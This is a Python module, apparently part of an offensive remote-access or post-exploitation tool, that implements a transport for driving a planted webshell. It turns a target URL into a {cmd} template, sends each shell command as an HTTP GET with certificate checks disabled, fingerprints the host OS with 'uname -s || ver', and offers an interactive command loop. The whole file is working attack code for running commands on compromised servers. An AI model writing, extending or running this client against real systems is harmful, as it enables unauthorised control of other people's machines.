"""HTTP(S) webshell transport: one GET per command, {cmd} template, extra params kept."""
import requests
import urllib3
from urllib.parse import quote, urlsplit, urlunsplit, parse_qsl

from .base import Transport, ExecResult, TransportError

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def make_template(url, param="cmd"):
    if "{cmd}" in url:
        return url
    parts = urlsplit(url)
    pairs = [f"{quote(k, safe='')}={quote(v, safe='')}"
             for k, v in parse_qsl(parts.query, keep_blank_values=True) if k != param]
    pairs.append(f"{quote(param, safe='')}={{cmd}}")
    return urlunsplit((parts.scheme, parts.netloc, parts.path, "&".join(pairs), parts.fragment))


class WebShellTransport(Transport):
    def __init__(self, template):
        self.template = template
        parts = urlsplit(template)
        self.peer = (parts.hostname or "?", 443 if parts.scheme == "https" else 80)
        self.label = f"webshell {parts.netloc}"

    def connect(self):
        probe = self.exec("uname -s 2>/dev/null || ver", 15)
        low = probe.output.lower()
        if "linux" in low or "darwin" in low:
            self.os_type = "linux"
        elif "windows" in low:
            self.os_type = "windows"

    def exec(self, cmd, timeout=60):
        url = self.template.replace("{cmd}", quote(cmd.strip(), safe=""))
        try:
            r = requests.get(url, timeout=timeout, verify=False)
        except requests.RequestException as e:
            raise TransportError(f"webshell request failed: {e}")
        text = r.text if r.status_code == 200 else f"[HTTP {r.status_code}]\n{r.text}"
        return ExecResult(text, None)

    def interactive(self):
        print("[webshell line mode - ']]' or Ctrl+C to detach]")
        while True:
            try:
                line = input()
            except (EOFError, KeyboardInterrupt):
                break
            if line.strip() == "]]":
                break
            if line.strip():
                print(self.exec(line, 60).output)

    def close(self):
        pass
